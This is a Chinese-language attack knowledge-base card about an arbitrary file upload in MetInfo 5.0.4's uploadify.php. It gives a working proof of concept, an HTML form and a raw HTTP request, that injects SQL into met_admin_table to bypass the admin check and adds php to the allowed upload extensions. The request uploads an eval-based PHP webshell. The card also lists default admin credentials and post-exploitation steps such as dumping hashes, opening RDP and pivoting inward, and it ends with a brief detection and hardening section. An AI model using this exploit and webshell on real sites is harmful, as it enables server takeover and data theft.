---
id: web-generic-file-upload-metinfo-uploadify-met-admin-table-injection-php
title: MetInfo 5.0.4 uploadify.php 任意文件上传：met_admin_table 参数注入绕过管理员校验 + met_file_format 追加 php 后缀 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: metinfo-uploadify-met-admin-table-injection-php-upload
tags:
- php
- metinfo
- file-upload
- sql-injection
- auth-bypass
- webshell
- cms
- uploadify
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1192
  verified_at: '2026-12-13T21:53:05+08:00'
  notes: 已对照原文与全部45张截图核对：uploadify.php PoC 参数、/upload/file/ 落地路径、SYSTEM 权限与原文一致；met_admin_table 注入解释已在卡中标注为公开 PoC 解释，原文未声明受影响区间。
url: /docs/web/generic/file-upload/web-generic-file-upload-metinfo-uploadify-met-admin-table-injection-php/
draft: false
kb_aliases:
- MetInfo 5.0.4 任意文件上传
- MetInfo uploadify.php getshell
- met_admin_table 注入
- met_file_format=jpg|php
- MetInfo 后台 getshell
---

## 一句话结论

MetInfo 5.0.4 的后台文件上传接口 `/admin/include/uploadify.php` 把管理员校验用的表名 `met_admin_table` 和允许上传的后缀列表 `met_file_format` 都取自请求参数：公开 PoC 在 `met_admin_table` 中注入 `met_admin_table where usertype=3#` 让管理员校验恒真，同时传 `met_file_format=jpg|php` 把 php 加入白名单，即可上传 PHP 木马到 `/upload/file/<时间戳>.php` 并直接访问执行；若 Web 中间件以高权限运行（如 phpStudy 默认的 SYSTEM），webshell 直接就是 SYSTEM 权限。

## 原理

- **管理员校验的表名可控**：`uploadify.php` 在无后台会话时需要用 `met_admin_table` 参数拼出管理员表并查询管理员身份。PoC 传入 `met_admin_table=met_admin_table where usertype=3#`，拼进查询后变成 `... FROM met_admin_table where usertype=3# ...`，`#` 把后续的用户名/口令条件注释掉，查询恒返回管理员记录，校验被绕过（公开 PoC 的构造；原文未分析源码，此为该 PoC 的公开解释）。
- **后缀白名单来自请求**：接口用 `met_file_format` 参数决定允许上传的扩展名。正常配置只允许图片，传 `jpg|php` 后 php 被当作合法后缀，文件按原名/时间戳保存为 `.php`。
- **落地路径可预测**：上传文件写入 `/upload/file/<时间戳>.php`，响应里回显该相对路径；Web 服务器按后缀交给 PHP 解析，直接执行。
- **权限取决于运行账户**：phpStudy 集成环境常以 SYSTEM 运行 Apache/PHP，因此一句话木马连接后 `whoami` 为 `nt authority\system`，可继续做本地哈希导出、开 3389 等后渗透动作。
- 成立根源是「安全决策参数来自客户端」：管理员表名、允许后缀都可由请求覆盖，服务端没有把它们固定为配置值或做允许集合校验。

## 触发条件

- 目标为 MetInfo 5.0.4（页脚/后台页显示 `Powered by MetInfo 5.0.4`；原文未声明受影响区间，其他版本需自行验证）。
- 能访问 `/admin/include/uploadify.php`，且该文件存在（MetInfo 5.x 后台目录结构）。
- 上传目录 `/upload/file/` 位于 Web 可访问路径且允许 PHP 解析。
- 原文先以默认管理员账号 `admin` + 弱口令 `admin123` 登录后台再使用该 PoC；PoC 自带 `met_admin_table` 注入构造，公开资料称用于绕过管理员校验，但原文未单独演示完全未登录场景，是否可纯未授权利用取决于该版本的校验实现。

## 利用步骤

1. 指纹识别：访问首页，页脚显示 `Powered by MetInfo 5.0.4`；后台入口为 `/admin/`。
2. 原文先用 `admin` / `admin123` 登录后台（默认账号 + 弱口令）。
3. 准备一个 HTML 上传表单（或直接 curl）：表单 action 指向 `http://<target>/admin/include/uploadify.php?tablepre=xx&met_lang=met_lang&lang=cn&met_admin_table=met_admin_table%20where%20usertype=3%23&metinfo_admin_id=1&metinfo_admin_pass=2&type=upfile&met_file_format=jpg|php`，文件字段名为 `Filedata`。
4. 选择 `shell.php`（如 `<?php eval($_POST['pass']);?>`）上传；响应回显 `/upload/file/<时间戳>.php`。
5. 访问该路径确认可执行，用菜刀/蚁剑等连接，`whoami` 查看权限（原文为 `nt authority\system`）。
6. 后续可上传 QuarksPwDump 导出本地哈希、开启 3389、建立代理进入内网。

## PoC

```html
<!-- 原文使用的本地 HTML 上传表单（域名/路径按目标替换） -->
<meta charset="utf-8">
<form enctype="multipart/form-data" method="post" name="myfrom"
      action="http://<target>/admin/include/uploadify.php?tablepre=xx&met_lang=met_lang&lang=cn&met_admin_table=met_admin_table%20where%20usertype=3%23&metinfo_admin_id=1&metinfo_admin_pass=2&type=upfile&met_file_format=jpg|php">
  <input name="Filedata" type="file" size="20">
  <input type="submit" name="Submit" value="提交信息">
</form>
```

```http
POST /admin/include/uploadify.php?tablepre=xx&met_lang=met_lang&lang=cn&met_admin_table=met_admin_table%20where%20usertype%3D3%23&metinfo_admin_id=1&metinfo_admin_pass=2&type=upfile&met_file_format=jpg%7Cphp HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="Filedata"; filename="shell.php"
Content-Type: application/octet-stream

<?php eval($_POST['pass']);?>
------X--
```

```text
# 响应回显落地路径（原文为 /upload/file/1585713906.php）
/upload/file/<时间戳>.php
```

## 变体与关联

- 同类「白名单来自请求参数」：`[[web-generic-file-upload-upload-allow-param-whitelist-bypass]]`（allow=php）；本卡的区别是白名单参数名为 `met_file_format`，且同一请求里还带 `met_admin_table` 注入用于伪造管理员校验。
- 同类「后台配置持久化扩容白名单」：`[[web-generic-file-upload-admin-upload-type-setting-append-php]]`。
- 同 CMS 其他入口：`[[web-generic-sqli-metinfo-parameter-admin-two-point]]`、`[[web-generic-sqli-metinfo-search-para-base64-blind]]`、`[[web-php-file-inclusion-metinfo-admin-route-loadtemp-dofetch-compile-include-rce]]`、`[[web-generic-auth-metinfo-member-login-md5-magic-hash]]`。
- 边界：上传目录禁止脚本执行、`open_basedir`/`disable_functions` 限制、接口在新版本已修复表名/后缀参数时失效；若只能登录后台且无法注入，则退化为后台任意上传。

## 检测与防御

- 检测：`uploadify.php` 请求中出现 `met_admin_table`、`met_file_format` 等参数被篡改（含 `where`、`#`、`|php` 特征）；`/upload/file/` 目录新增 `.php` 文件并被请求执行；Web 进程以 SYSTEM 运行时重点告警。
- 修复：升级 MetInfo 到修复版本；将管理员表名与允许后缀固定在服务端配置/代码中，禁止请求参数覆盖；`met_admin_table` 只允许白名单表名。
- 加固：上传目录与 Web 可执行目录分离，禁止上传目录解析 PHP；Web 服务以低权限账户运行；对 `upload` 目录做文件完整性监控。
